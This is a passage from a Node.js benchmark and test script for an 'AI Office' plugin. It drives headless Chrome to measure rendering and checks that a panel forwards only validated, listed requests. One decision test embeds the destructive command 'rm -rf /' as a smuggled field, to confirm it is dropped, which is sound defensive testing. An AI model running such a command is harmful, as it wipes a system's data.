// Runs the real page in headless Chrome: draw calls, frame rate and CPU, or repeatable screenshots.
// node scripts/bench.mjs [perf|shots|list|smoke|panel|readme|video] [project root] [output folder]
// ONLY=client,decide,stopped,blind,reader,proof runs only those parts of panel
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { spawn, execFileSync } from 'node:child_process'
import { createServer } from 'node:http'
import { fileURLToPath } from 'node:url'
import { build } from 'esbuild'
import { office, showcase, showcaseAnswer, showcaseTrees } from '../game/demo.mjs'
import { seatPeople } from '../game/seats.mjs'
import { makeFilm } from './video.mjs'

const here = fileURLToPath(new URL('..', import.meta.url))
const [mode = 'perf', root = here, out = path.join(os.tmpdir(), 'ai-office-bench')] = process.argv.slice(2)
const BROWSERS = ['/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', '/usr/bin/google-chrome', '/usr/bin/google-chrome-stable', '/usr/bin/chromium', '/usr/bin/chromium-browser', '/snap/bin/chromium']
const CHROME = process.env.CHROME || BROWSERS.find(f => fs.existsSync(f))
if (!CHROME) throw new Error('Chrome was not found: set CHROME to its path')
fs.mkdirSync(out, { recursive: true })

const bundle = await build({ entryPoints: [path.join(root, 'game/main.js')], bundle: true, minify: true, format: 'iife', write: false, legalComments: 'none', nodePaths: [path.join(here, 'node_modules')] })
const game = bundle.outputFiles[0].text

// Fixed randomness, draw call counting and, for screenshots, a clock that only moves when told to
const harness = `(() => {
  let seed = 5; Math.random = () => (seed = (seed * 16807) % 2147483647) / 2147483647
  const n = window.__n = { draws: 0, frames: 0, uploads: 0, tris: 0, live: 0 }; let inFrame = false
  const G = WebGL2RenderingContext.prototype
  for (const [k, d] of [['createBuffer', 1], ['deleteBuffer', -1]]) { const f = G[k]; G[k] = function (...a) { if (d > 0 || a[0]) n.live += d; return f.apply(this, a) } }
  for (const k of ['drawArrays', 'drawElements', 'drawArraysInstanced', 'drawElementsInstanced']) { const f = G[k]; G[k] = function (...a) { n.draws++; inFrame = true; return f.apply(this, a) } }
  for (const k of ['texImage2D', 'texSubImage2D']) { const f = G[k]; G[k] = function (...a) { n.uploads++; return f.apply(this, a) } }
  const raf = window.requestAnimationFrame.bind(window)
  window.__painted = () => new Promise(done => raf(() => raf(done)))
  if (location.hash !== '#virtual') { window.requestAnimationFrame = f => raf(t => { inFrame = false; f(t); if (inFrame) n.frames++ }); return }
  let queue = [], clock = 1000; const RealDate = Date, START = new RealDate(2026, 0, 15, location.search === '?night' ? 23 : 14, 8, 0).getTime()
  window.Date = class extends RealDate { constructor(...a) { a.length ? super(...a) : super(START + clock) } static now() { return START + clock } }
  performance.now = () => clock; window.requestAnimationFrame = f => queue.push(f)
  const timers = []; window.setInterval = f => timers.push(f); window.__timers = () => timers.forEach(f => f())
  window.__step = (frames, ms = 1000 / 30) => { for (let i = 0; i < frames; i++) { clock += ms; const q = queue; queue = []; for (const f of q) f(clock) } }
})()`
const html = fs.readFileSync(path.join(root, 'office.html'), 'utf8').replace('<script>/*GAME*/', () => `<script>${harness}</script><script>/*GAME*/`).replace('/*GAME*/', () => game.replace(/<\/script/gi, '<\\/script'))
fs.writeFileSync(path.join(out, 'bench.html'), html)
// Sandboxed the way the panel's frame is, which blocks forms and storage
const server = createServer((request, response) => response.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': 'sandbox allow-scripts' }).end(html))
await new Promise(r => server.listen(0, '127.0.0.1', r))
// The same page with its insides on window, for checks the screen alone cannot make
const hooked = async () => {
  const contents = "import './main.js'; import { nabil } from './nabil.js'; import { office, workers } from './state.js'; import { player } from './player.js'; window.__office = { nabil, office, workers, player }"
  const code = (await build({ stdin: { contents, resolveDir: path.join(root, 'game') }, bundle: true, minify: true, format: 'iife', write: false, legalComments: 'none', nodePaths: [path.join(here, 'node_modules')] })).outputFiles[0].text
  const page = path.join(out, 'hooked.html'); fs.writeFileSync(page, html.replace(game.replace(/<\/script/gi, '<\\/script'), () => code.replace(/<\/script/gi, '<\\/script'))); return page
}

const profile = fs.mkdtempSync(path.join(os.tmpdir(), 'ao-chrome-'))
const chrome = spawn(CHROME, ['--headless=new', ...process.platform === 'darwin' ? ['--use-angle=metal'] : [], '--enable-gpu', '--hide-scrollbars', '--window-size=1400,900', '--remote-debugging-port=0', `--user-data-dir=${profile}`, '--no-first-run', 'about:blank'], { stdio: 'ignore' })
// A crash must not leave the browser running
process.on('exit', () => {
  chrome.kill('SIGKILL')
  try { fs.rmSync(profile, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 }) } catch {}
})
// A bench cut short would leave its browser running
for (const signal of ['SIGINT', 'SIGTERM', 'SIGHUP']) process.on(signal, () => process.exit(1))
const sleep = ms => new Promise(r => setTimeout(r, ms))
let port; for (let i = 0; i < 100 && !port; i++) { await sleep(100); try { port = fs.readFileSync(path.join(profile, 'DevToolsActivePort'), 'utf8').split('\n')[0] } catch { /* starting */ } }
const tab = (await (await fetch(`http://127.0.0.1:${port}/json/list`)).json()).find(t => t.type === 'page')
const ws = new WebSocket(tab.webSocketDebuggerUrl); await new Promise(r => ws.onopen = r)
let id = 0; const waiting = new Map(), errors = []
let loaded = () => {}
ws.onmessage = e => { const m = JSON.parse(e.data); if (m.id) { waiting.get(m.id)?.(m); waiting.delete(m.id) } else if (m.method === 'Page.loadEventFired') loaded(); else if (m.method === 'Runtime.exceptionThrown') errors.push(m.params.exceptionDetails.exception?.description || m.params.exceptionDetails.text) }
const command = (method, params = {}) => new Promise((ok, no) => { waiting.set(++id, m => m.error ? no(new Error(method + ': ' + m.error.message)) : ok(m.result)); ws.send(JSON.stringify({ id, method, params })) })
// Chrome applies a new size, and says what is on screen, only as it renders, so that is waited for
const send = async (method, params) => { const result = await command(method, params); if (method === 'Emulation.setDeviceMetricsOverride') await run('window.__painted?.()'); return result }
const run = async expression => (await send('Runtime.evaluate', { expression, returnByValue: true, awaitPromise: true })).result.value

// Several sessions at once: each entry is a lead's id and how many teammates it has
const sessions = (spec, away = []) => {
  const data = office(spec.reduce((n, [, size]) => n + 1 + size, 0)); let i = 0
  for (const [id, size] of spec) for (let k = 0; k <= size; k++) Object.assign(data.people[i++], { id: k ? id + k : id, lead: !k, session: id, name: k ? `${id} mate ${k}` : `${id} lead`, task: 'Session ' + id, blocker: null, status: 'working' })
  data.sessions = spec.map(([id]) => ({ id, name: 'Session ' + id, project: 'demo' })); data.needs = []; data.warnings = []
  data.people = data.people.filter(p => !away.includes(p.id))
  return data
}
// Two projects in two chats, one person at home, for the list view
const projects = () => {
  const data = showcase(office(1).now - 14 * 60000)
  data.sessions = [{ id: 'p0', name: 'Demo shop', project: 'shop' }, { id: 'p8', name: 'Payments page', project: 'payments' }]
  data.people.forEach((p, i) => { p.session = i < 8 ? 'p0' : 'p8' })
  data.sessions.push({ id: 'gone', name: 'Release notes', project: 'docs-site' })
  data.home = [{ id: 'gone', name: 'Lead · Fable', task: 'Tidy the release notes', agentId: '', at: data.now - 25 * 60000, last: 'Ran the tests', place: { app: 'Terminal', folder: 'docs-site' } }]
  return data
}
// What the page asks of the panel; that it is seen or focused is news, not a request
const recordRequests = () => run(`window.__sent = []; addEventListener('message', e => { if (!['people', 'marker', 'isSeen', 'isFocused', 'worktrees', 'command', 'read', 'card'].some(k => k in e.data)) __sent.push(JSON.stringify(e.data)) })`)
// Messages arrive in the order posted, so once a marker is back everything before it has been handled
const delivered = (first = '') => run(`new Promise(ok => { ${first}; addEventListener('message', function done(e) { if (e.data?.marker) { removeEventListener('message', done); window.__painted().then(ok) } }); postMessage({ marker: true }, '*') })`)
const post = data => delivered(`postMessage(${JSON.stringify(data)}, '*')`), feed = (count, isEmpty) => post(office(count, isEmpty))
const visit = async url => { const load = new Promise(ok => loaded = ok); await send('Page.navigate', { url }); await load }
const open = hash => visit(`http://127.0.0.1:${server.address().port}/?${Math.random()}${hash}`)

// The listing draws the icon, so it has to ship with the plugin
function checkIcon(check) {
  const read = name => fs.existsSync(path.join(root, name)) ? fs.readFileSync(path.join(root, name)) : Buffer.alloc(0)
  const { icon = '' } = JSON.parse(read('paseo-plugin.json')), png = icon ? read(icon) : Buffer.alloc(0)
  check('the listing has a 256 px icon that ships', png.toString('latin1', 1, 4) === 'PNG' && png.readUInt32BE(16) === 256 && png.readUInt32BE(20) === 256 && JSON.parse(read('package.json')).files.includes(icon))
}

// The Paseo side runs in Node against stand-ins for the app, so what it registers and sends can be read back
async function checkClient(check) {
  const stubs = {
    react: 'export const useState = v => globalThis.__app.state(v), useRef = v => ({ current: v }), useEffect = run => globalThis.__app.effect(run), useSyncExternalStore = (_, read) => read()',
    'react/jsx-runtime': 'export const jsx = (type, props) => ({ type, props }), jsxs = jsx, Fragment = "Fragment"',
    'react-native': 'export const View = "View", Text = "Text", Platform = { OS: "ios" }',
    '@tanstack/react-query': 'export const useQuery = options => globalThis.__app.query(options)',
    '@getpaseo/plugin/client': 'export const useRpc = contract => async input => globalThis.__app.call(contract.name, input), usePaseo = () => globalThis.__app.paseo, useComposers = ({ agentId }) => globalThis.__app.composers[agentId] || [], useWorkspaceLayout = (_, select) => select(globalThis.__app.layout || { tabs: [], focusedTabId: null }), openExternalUrl = async url => { globalThis.__app.opened?.push(url) }',
    '@getpaseo/plugin/client/ui': 'export const ComposerPill = "ComposerPill", HtmlFrame = "HtmlFrame", SidebarRow = "SidebarRow"',
  }
  const standIn = { name: 'app', setup: b => { b.onResolve({ filter: /^(react|react\/jsx-runtime|react-native|@tanstack\/react-query|@getpaseo\/plugin\/client(\/ui)?)$/ }, a => ({ path: a.path, namespace: 'app' })); b.onLoad({ filter: /.*/, namespace: 'app' }, a => ({ contents: stubs[a.path] })) } }
  const file = path.join(out, 'client.mjs')
  await build({ entryPoints: [path.join(root, 'index.client.tsx')], bundle: true, format: 'esm', platform: 'node', jsx: 'automatic', outfile: file, plugins: [standIn], nodePaths: [path.join(here, 'node_modules')] })
  const contribute = (await import(file + '?' + Date.now())).default
  const calls = [], queries = [], opens = [], app = globalThis.__app = { reading: { needs: 3 }, state: v => [typeof v === 'function' ? v() : v, () => {}], effect: () => {}, call: (name, input) => (calls.push([name, input]), { status: 'sent' }), query: options => (queries.push(options), { data: app.reading, error: app.error, refetch: () => {} }) }
  const register = names => { const seen = {}; contribute({ ...Object.fromEntries(names.map(n => [n, item => { seen[item.id === 'read' ? 'readPill' : n] = item }])), workspaceLayout: () => ({ open: (...to) => opens.push(to) }) }); return seen }
  const every = ['addAgentPanel', 'addComposerPillItem', 'addScreen', 'addSidebarHeaderItem', 'addCommandCenterItem'], full = register(every)
  check('a screen, a sidebar row and a command are added', every.every(n => full[n]) && full.addCommandCenterItem.context === 'global' && full.addCommandCenterItem.title === 'Open AI Office')
  const bare = register(every.slice(0, 2))
  check('an app without them keeps the panel and the pill', !!bare.addAgentPanel && !!bare.addComposerPillItem)
  let opened; full.addCommandCenterItem?.onSelect({ openScreen: to => { opened = to.screenId } })
  check('the command opens the screen', !!opened && opened === full.addScreen?.id)
  const props = { theme: { colors: {} }, host: { id: 'h' }, layout: {}, currentScreen: null, openScreen: () => {}, agentId: 'agent-1', workspaceId: 'w', params: { agentId: 'agent-1' } }
  const render = item => { let node = { type: item?.Component, props }; while (typeof node?.type === 'function') node = node.type(node.props); return node?.props || {} }
  queries.length = 0
  const row = render(full.addSidebarHeaderItem), pill = render(full.addComposerPillItem)
  check('the sidebar row and the pill say how many need you', row.trailing?.props.children === 3 && pill.label === 'Office · 3 need you')
  check('and share one query, every 10 s', queries.length === 2 && queries.every(q => q.refetchInterval === 10000 && String(q.queryKey) === String(queries[0].queryKey)))
  app.reading = { needs: 0 }; check('nothing trails the row at zero', !!full.addSidebarHeaderItem && !render(full.addSidebarHeaderItem).trailing)
  check('no Read over a chat without a long answer', !render(full.readPill).label)
  app.reading = { needs: 0, answers: [{ agentId: 'agent-2', person: 'p2', id: 'long' }] }; check('nor for the answer of another chat', !render(full.readPill).label)
  app.reading.answers[0].agentId = 'agent-1'; const readPill = render(full.readPill); readPill.onPress?.()
  check('one with a long answer has Read, which opens the office beside it', readPill.label === 'Read' && JSON.stringify(opens) === '[[{"panelId":"office","params":{"agentId":"agent-1"}},{"placement":{"type":"beside"}}]]')
  // Before the first answer there is nothing to say; a count that fails is never shown as nothing
  const unread = "The office can't be read", both = () => [render(full.addSidebarHeaderItem), render(full.addComposerPillItem)]
  app.reading = undefined; const [early, earlyPill] = both()
  check('before any answer the row and the pill say nothing', !early.trailing && earlyPill.label === 'Office' && !earlyPill.title)
  app.error = new Error('no')
  for (const [reading, when] of [[undefined, 'the first'], [{ needs: 3 }, 'a later']]) {
    app.reading = reading; const [row, pill] = both()
    check(`when ${when} count fails the row and the pill show "?" and say why`, row.trailing?.props.children === '?' && row.trailing.props.accessibilityLabel === unread && pill.label === 'Office · ?' && pill.title === unread)
  }
  app.error = undefined; app.reading = { needs: 0 }
  await queries[0]?.queryFn(); check('the count is all they ask for', JSON.stringify(calls.splice(0)) === '[["office.count",{}]]')
  app.reading = office(12); const reads = async item => { queries.length = 0; render(item); await queries[0]?.queryFn(); return JSON.stringify(calls.splice(0)[0]?.[1]) }
  const asRemembered = agentId => JSON.stringify({ session: '', isPanel: true, agentId })
  check('the screen asks for the view chosen last, and the panel says which chat it is beside', await reads(full.addScreen) === asRemembered('') && await reads(full.addAgentPanel) === asRemembered('agent-1'))
  app.layout = { focusedTabId: 't2', tabs: [{ id: 't1', panelId: 'paseo/agent', params: { agentId: 'agent-1' } }, { id: 't2', panelId: 'paseo/agent', params: { agentId: 'agent-2' } }, { id: 't3', panelId: 'office', params: { agentId: 'agent-1' } }] }
  check('the panel follows the chat in front', await reads(full.addAgentPanel) === asRemembered('agent-2'))
  app.layout.focusedTabId = 't3'; check('and the focus on the office itself changes nothing', await reads(full.addAgentPanel) === asRemembered('agent-1')); app.layout = undefined
  // The page only asks; these are the checks the panel makes before anything is sent
  const url = 'https://github.com/demo/demo/pull/103', reading = office(12); Object.assign(reading.prs[2], { fix: 'checks' }); app.reading = reading
  const posted = [], find = node => Array.isArray(node) ? node.map(find).find(Boolean) : node?.type === 'HtmlFrame' ? node.props : node?.props && find(node.props.children)
  let node = { type: full.addAgentPanel.Component, props }; while (typeof node.type === 'function') node = node.type(node.props)
  const frame = find(node); frame.props = null; if (frame.ref) frame.ref.current = { postMessage: m => posted.push(m) }
  const ask = async message => { posted.length = 0; calls.length = 0; frame.onMessage(message); await new Promise(r => setImmediate(r)); return JSON.stringify([calls, posted.map(m => m.answered)]) }
  const answer = (key, status) => ({ key, status })
  check('a listed pull request that needs a fix is asked about', await ask({ askFix: url }) === JSON.stringify([[['office.ask_fix', { url }]], [answer('fix:' + url, 'sent')]]))
  const stray = 'https://github.com/demo/demo/pull/999', quiet = reading.prs[0].url
  check('one that is not listed is not', await ask({ askFix: stray }) === JSON.stringify([[], [answer('fix:' + stray, 'gone')]]))
  reading.prs[2].isChatClosed = true
  check('nor one whose chat is closed', await ask({ askFix: url }) === JSON.stringify([[], [answer('fix:' + url, 'refused')]]))
  reading.prs[2].isChatClosed = false
  check('nor one with nothing to fix', await ask({ askFix: quiet }) === JSON.stringify([[], [answer('fix:' + quiet, 'refused')]]))
  // With the effects run, as on mount: a panel is ready and the cache may still hold an earlier reading
  const plain = { state: app.state, effect: app.effect, query: app.query }
  const mounted = isFetchedAfterMount => {
    const effects = []; posted.length = 0
    Object.assign(app, { state: v => [v === false ? true : typeof v === 'function' ? v() : v, () => {}], effect: run => effects.push(run), query: () => ({ data: reading, isFetchedAfterMount, refetch: () => {} }) })
    let node = { type: full.addAgentPanel.Component, props }; while (typeof node.type === 'function') node = node.type(node.props)
    const shown = find(node); if (shown.ref) shown.ref.current = frame.ref.current
    for (const run of effects) run()
    Object.assign(app, plain); return posted.filter(m => m.people).length
  }
  const passed = () => JSON.stringify(posted.filter(m => m.openAnswer)), wish = '[{"openAnswer":{"person":"p2","id":"long"}}]'
  check('a cached reading of an earlier panel is not passed on', mounted(false) === 0 && passed() === '[]')
  check('and a fresh one is', mounted(true) === 1)
  check('what the pill asked for waits until a reading has it', passed() === '[]')
  reading.answers = [{ person: 'p2', name: 'Demo', agentId: 'agent-1', answer: { id: 'long', at: 1 } }]; mounted(true); const first = passed(); mounted(true)
  check('and then reaches the page once', first === wish && passed() === '[]')
  check('a chosen view is kept', await ask({ remember: { session: 's' } }) === JSON.stringify([[['office.remember', { session: 's' }]], []]))
  check('and so is the list switch', await ask({ remember: { isList: true } }) === JSON.stringify([[['office.remember', { isList: true }]], []]))
  check('and so is a minimized panel', await ask({ remember: { isFolded: true } }) === JSON.stringify([[['office.remember', { isFolded: true }]], []]))
  check('nothing else is passed on as a choice', await ask({ remember: { isList: 'yes', isFolded: 1, session: 7, other: 1 } }) === JSON.stringify([[], []]) && await ask({ remember: {} }) === JSON.stringify([[], []]))
  const done = { id: 's:1', agentId: 'agent-done', person: 'p1', who: 'Worker 1', session: 'Demo', text: 'Done.', at: reading.now, tool: 'claude', provider: '', isOld: false, place: null }
  reading.ready = [done]; const chats = []
  node = { type: full.addAgentPanel.Component, props: { ...props, navigation: { openAgent: to => chats.push(to.agentId) } } }; while (typeof node.type === 'function') node = node.type(node.props)
  const marked = find(node); if (marked.ref) marked.ref.current = frame.ref.current
  calls.length = 0; marked.onMessage({ open: 'agent-done' }); await new Promise(r => setImmediate(r))
  check('opening a chat marks its finished turn looked at', chats.join() === 'agent-done' && JSON.stringify(calls) === '[["office.dismiss",{"needId":"s:1"}]]')
  calls.length = 0; marked.onMessage({ open: 'agent-1' }); await new Promise(r => setImmediate(r)); check('and no other', calls.length === 0 && chats.join() === 'agent-done,agent-1')
  check('a finished turn can be marked looked at', await ask({ dismiss: 's:1' }) === JSON.stringify([[['office.dismiss', { needId: 's:1' }]], [answer('dismiss:s:1', 'sent')]]))
  app.call = (name, input) => (calls.push([name, input]), Promise.resolve({ status: 'sent', rows: [] }))
  posted.length = 0; calls.length = 0; marked.onMessage({ setup: true }); await new Promise(r => setImmediate(r))
  check('the setup check is read when asked for', JSON.stringify([calls, posted]) === '[[["office.setup",{}]],[{"setup":{"rows":[]}}]]')
  // Worktrees: read when the page asks, and only what was listed may be opened or removed
  const trees = showcaseTrees(1), links = [], chatted = []
  app.call = (name, input) => (calls.push([name, input]), Promise.resolve(name === 'office.worktrees' ? trees : { status: 'ready', command: 'git worktree remove x' }))
  node = { type: full.addAgentPanel.Component, props: { ...props, navigation: { openAgent: to => chatted.push(to.agentId) } } }; while (typeof node.type === 'function') node = node.type(node.props)
  const tree = find(node); if (tree.ref) tree.ref.current = frame.ref.current
  const say = async message => { posted.length = 0; calls.length = 0; tree.onMessage(message); await new Promise(r => setImmediate(r)); return JSON.stringify([calls, posted]) }
  check('a remove command is not asked for a worktree the page was never given', await say({ removeCommand: 't4' }) === JSON.stringify([[], [{ command: { id: 't4', status: 'failed', command: '' } }]]))
  check('only a yes or no asks for the worktrees', await say({ readWorktrees: 'yes' }) === '[[],[]]' && await say({ removeCommand: 4 }) === '[[],[]]')
  check('the worktrees are read when asked for', await say({ readWorktrees: true }) === JSON.stringify([[['office.worktrees', { isFresh: true }]], [{ worktrees: trees }]]))
  check('a listed one that can go gets its command', await say({ removeCommand: 't4' }) === JSON.stringify([[['office.remove_command', { id: 't4' }]], [{ command: { id: 't4', status: 'ready', command: 'git worktree remove x' } }]]))
  check('and one that cannot does not', await say({ removeCommand: 't3' }) === JSON.stringify([[], [{ command: { id: 't3', status: 'failed', command: '' } }]]))
  Object.assign(trees.rows[1].chats[0], { person: '', agentId: 'agent-tree' }); await say({ readWorktrees: false }); await say({ open: 'agent-tree' })
  check('a chat named by a worktree can be opened', chatted.join() === 'agent-tree')
  const only = 'https://github.com/demo/demo/pull/555'; app.opened = []; trees.rows[1].pr.url = only; await say({ readWorktrees: false }); await say({ url: only }); await say({ url: 'https://github.com/demo/demo/pull/556' })
  check('and so can its pull request, but none other', app.opened.join() === only)
  app.call = (name, input) => (calls.push([name, input]), Promise.reject(new Error('no git')))
  check('a failed reading says why', (await say({ readWorktrees: false })).includes('{"worktrees":{"error":"no git"}}'))
  app.call = (name, input) => (calls.push([name, input]), { status: 'sent' })
  await checkTuner(check, { app, full, props, reading, posted })
  check('switching the view alone keeps nothing', await ask({ session: 'all' }) === JSON.stringify([[], []]))
  reading.choices = { canChange: true, on: { notify: false } }
  check('a switch is passed on, with its name and state only', await ask({ choose: { name: 'notify', isOn: true, more: 1 } }) === JSON.stringify([[['office.choose', { name: 'notify', isOn: true }]], [answer('choice:notify', 'sent')]]))
  check('but not one the reading does not have, nor half of one', await ask({ choose: { name: 'show', isOn: true } }) === JSON.stringify([[], [answer('choice:show', 'refused')]]) && await ask({ choose: { name: 'notify', isOn: 'yes' } }) === '[[],[]]')
  const chat = { id: 'c1', name: 'Demo', project: 'demo', isOn: false, isHere: true, others: 2, canChange: true }; reading.shows = [chat, { ...chat, id: 'c2', canChange: false }]
  const shown = (status, id) => JSON.stringify([[], [answer('show:' + id, status)]])
  check('a listed chat is shown, with the count the reading says', await ask({ showChat: { id: 'c1', isOn: true, others: 9, more: 1 } }) === JSON.stringify([[['office.show_chat', { id: 'c1', isOn: true, others: 2 }]], [answer('show:c1', 'sent')]]))
  check('but not one the reading does not have or cannot change, nor half of one', await ask({ showChat: { id: 'zz', isOn: true } }) === shown('gone', 'zz') && await ask({ showChat: { id: 'c2', isOn: true } }) === shown('refused', 'c2') && await ask({ showChat: { id: 'c1' } }) === '[[],[]]' && await ask({ showChat: { id: 7, isOn: true } }) === '[[],[]]')
  reading.choices = { canChange: false, on: {} }; check('nor any while the file cannot be written', await ask({ showChat: { id: 'c1', isOn: true } }) === shown('refused', 'c1'))
  reading.choices = { canChange: true, on: { notify: false } }; delete reading.shows
  reading.people[1].canAskCodex = false; check('Codex is not asked for somebody who cannot', await ask({ askCodex: 'p1' }) === JSON.stringify([[], [answer('codex:p1', reading.people[1].status === 'idle' ? 'refused' : 'busy')]]) && await ask({ askCodex: 'zz' }) === JSON.stringify([[], [answer('codex:zz', 'gone')]]))
  reading.people[1].canAskCodex = true; check('and only the id goes on for one who can', await ask({ askCodex: 'p1' }) === JSON.stringify([[['office.ask_codex', { person: 'p1' }]], [answer('codex:p1', 'sent')]]))
  const stop = reading.needs[1], resumed = (status, id = stop.id) => JSON.stringify([[], [answer('resume:' + id, status)]])
  stop.resume = { state: 'early', at: 1 }; check('a stop that is not ready is not continued, nor one that is gone', await ask({ resume: stop.id }) === resumed('refused') && await ask({ resume: 'zz' }) === resumed('gone', 'zz'))
  stop.resume.state = 'ready'; check('a ready one passes on its id only', await ask({ resume: stop.id }) === JSON.stringify([[['office.resume', { needId: stop.id }]], [answer('resume:' + stop.id, 'sent')]]))
  calls.length = 0; frame.onMessage({ resume: stop.id }); frame.onMessage({ resume: stop.id }); await new Promise(r => setImmediate(r))
  check('and is sent once for two quick clicks', calls.length === 1)
  // An answer to read: only one the latest reading lists for that person, and its text comes back as it is
  const listed = person => ({ person, name: 'Demo', agentId: '', answer: { id: 'long', at: 1 } })
  reading.answers = [listed('p0')]; const page = { status: 'ready', at: 1, isCut: false, intro: [], sections: [] }, none = { at: 0, isCut: false, intro: [], sections: [] }
  app.call = (name, input) => (calls.push([name, input]), page)
  const wanted = async readAnswer => { await ask({ readAnswer }); return JSON.stringify([calls, posted]) }, asked = [['office.read_answer', { person: 'p0', id: 'long' }]]
  const back = (person, id, status, rest = none) => ({ read: { ...rest, status, person, id } })
  check('a listed answer is read, and only its two ids go on', await wanted({ person: 'p0', id: 'long', more: 1 }) === JSON.stringify([asked, [{ read: { ...none, at: 1, status: 'ready', person: 'p0', id: 'long' } }]]))
  for (const [person, id] of [['p0', 'older'], ['p1', 'long'], ['zz', 'long']]) check(`the answer ${id} of ${person} is not`, await wanted({ person, id }) === JSON.stringify([[], [back(person, id, 'gone')]]))
  reading.answers.push(listed('h1'), listed('far'))
  for (const person of ['h1', 'far']) check(`one of ${person === 'h1' ? 'somebody at home' : 'a Ready row out of view'} is read too`, JSON.parse(await wanted({ person, id: 'long' }))[0].length === 1 && await wanted({ person, id: 'other' }) === JSON.stringify([[], [back(person, 'other', 'gone')]]))
  check('nor one without both ids', await wanted({ person: 'p0' }) === '[[],[]]' && await wanted({ person: 0, id: 'long' }) === '[[],[]]')
  app.call = (name, input) => (calls.push([name, input]), Promise.reject(new Error('lost'))); check('a failed one says only that', await wanted({ person: 'p0', id: 'long' }) === JSON.stringify([asked, [back('p0', 'long', 'failed')]]))
  // A decision: only ids, the seal and the choice, and only for the command as last read
  app.call = (name, input) => (calls.push([name, input]), { status: 'sent' })
  Object.assign(reading.needs[2], { answer: 'decide', permission: { command: 'ls', folder: '', says: '', isBackground: false, isOutsideSandbox: false, isRisky: false, seal: 'abc' } })
  const chosen = { id: 'n5', seal: 'abc', decision: 'allow', isConfirmed: false }, said = (status, key = 'decide:n5:abc') => [answer(key, status)]
  check('a decision passes on the id, the seal and the choice only', await ask({ decide: { ...chosen, command: 'rm -rf /', updatedInput: {} } }) === JSON.stringify([[['office.decide', { needId: 'n5', seal: 'abc', decision: 'allow', isConfirmed: false }]], said('sent')]))
  check('nothing else is taken for one', (await Promise.all([{ decision: 'allow_always' }, { isConfirmed: 'yes' }, { seal: 1 }, { id: 5 }].map(patch => { calls.length = 0; posted.length = 0; frame.onMessage({ decide: { ...chosen, ...patch } }); return calls.length + posted.length }))).every(n => n === 0))
  check('an old seal sends nothing', await ask({ decide: { ...chosen, seal: 'old' } }) === JSON.stringify([[], said('changed', 'decide:n5:old')]))
  check('nor does a need that is gone', await ask({ decide: { ...chosen, id: 'zz' } }) === JSON.stringify([[], said('gone', 'decide:zz:abc')]))
  check('nor one that offers no decision', await ask({ decide: { ...chosen, id: 'n4' } }) === JSON.stringify([[], said('refused', 'decide:n4:abc')]))
  calls.length = 0; posted.length = 0; frame.onMessage({ decide: chosen }); frame.onMessage({ decide: chosen }); await new Promise(r => setImmediate(r))
  check('two quick clicks call the server once', calls.length === 1)
  const failing = { data: reading, error: new Error('lost'), refetch: () => {} }, was = app.query; app.query = () => failing
  node = { type: full.addAgentPanel.Component, props }; while (typeof node.type === 'function') node = node.type(node.props)
  const behind = find(node); if (behind.ref) behind.ref.current = frame.ref.current; app.query = was
  calls.length = 0; posted.length = 0; behind.onMessage({ decide: chosen }); await new Promise(r => setImmediate(r))
  check('and none after a failed reading', calls.length === 0 && posted[0]?.answered.status === 'failed')
  calls.length = 0; posted.length = 0; behind.onMessage({ resume: stop.id }); await new Promise(r => setImmediate(r))
  check('nor is a chat continued then', calls.length === 0 && posted[0]?.answered.status === 'failed')
  reading.choices = { canChange: false, on: { notify: false } }; node = { type: full.addAgentPanel.Component, props }; while (typeof node.type === 'function') node = node.type(node.props)
  const locked = find(node); if (locked.ref) locked.ref.current = frame.ref.current
  posted.length = 0; calls.length = 0; locked.onMessage({ choose: { name: 'notify', isOn: true } })
  check('but not when the settings cannot be written', calls.length === 0 && posted[0]?.answered.status === 'refused')
}

// Finished turns sit under the needs and count for nothing
async function checkReady(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  const done = (i, ago, patch) => ({ id: 's:' + i, person: 'p' + i, agentId: 'agent-' + i, who: 'Worker ' + i, session: 'Demo', text: 'Let me know which option you prefer.', at: office(12).now - ago, tool: 'claude', provider: '', isOld: false, place: null, ...patch })
  const reading = () => ({ ...office(12), ready: [done(8, 60000), done(10, 3600000, { agentId: '' }), done(11, 30 * 3600000, { isOld: true })] })
  const groups = () => run(`[...document.querySelectorAll('#items .group')].map(g => g.firstChild.textContent + ':' + g.querySelector('span').textContent).join()`)
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(office(12)); await run('__step(10)'); await post(reading()); await run('__step(30)'); await sent()
  check('finished turns are listed under the needs, the old one under Older', await groups() === 'Ready to look at:2,Other chats:5,Older:1' && await run(`[...document.querySelectorAll('#items .item')].map(i => i.dataset.id).join()`) === 'n3,n4,n5,n7,s:10,s:8')
  check('and count for nothing', await text('#tabs [data-tab=needs] span') === '4' && await text('#chips [data-status=waiting]') === '4 need you' && await run(`document.querySelector('.tag.nabil small').hidden`))
  await click('[data-id="s:8"] .go'); check('its chat can be opened', (await sent()) === '{"open":"agent-8"}')
  await click('[data-id="s:10"] .go'); check('without one its card is', (await sent()) === '' && await text('#card h2') === 'Worker 10'); await click('#card .close'); await run('__step(30)')
  await click('[data-id="s:8"] .drop'); await run(`document.querySelector('[data-id="s:8"] .drop').click()`)
  check('Looked at is sent once', (await sent()) === '{"dismiss":"s:8"}' && await text('[data-id="s:8"] .state') === 'Sending…')
  await post({ answered: { key: 'dismiss:s:8', status: 'sent' } }); await run('__step(3)'); check('and says so', await text('[data-id="s:8"] .state') === 'Looked at')
  await click('#items .group'); check('the group folds', await run(`!document.querySelector('[data-id="s:8"]')`))
}

// The setup view draws what the server found, as text
async function checkSetup(check) {
  const sent = async () => { await delivered(); return run(`__sent.splice(0).join(' ')`) }
  const text = sel => run(`document.querySelector(${JSON.stringify(sel)})?.textContent || ''`), click = sel => run(`document.querySelector(${JSON.stringify(sel)}).click(); __step(10)`)
  await open('#virtual'); await run('__step(2)'); await recordRequests(); await post(office(12)); await run('__step(10)'); await sent()
  await click('#open-setup')
  check('the head button asks for the setup check', (await sent()) === '{"setup":true}' && await text('#items .empty') === 'Checking…' && await run(`!document.querySelector('#body').hidden && !document.querySelector('#tabs [aria-selected=true]')`))
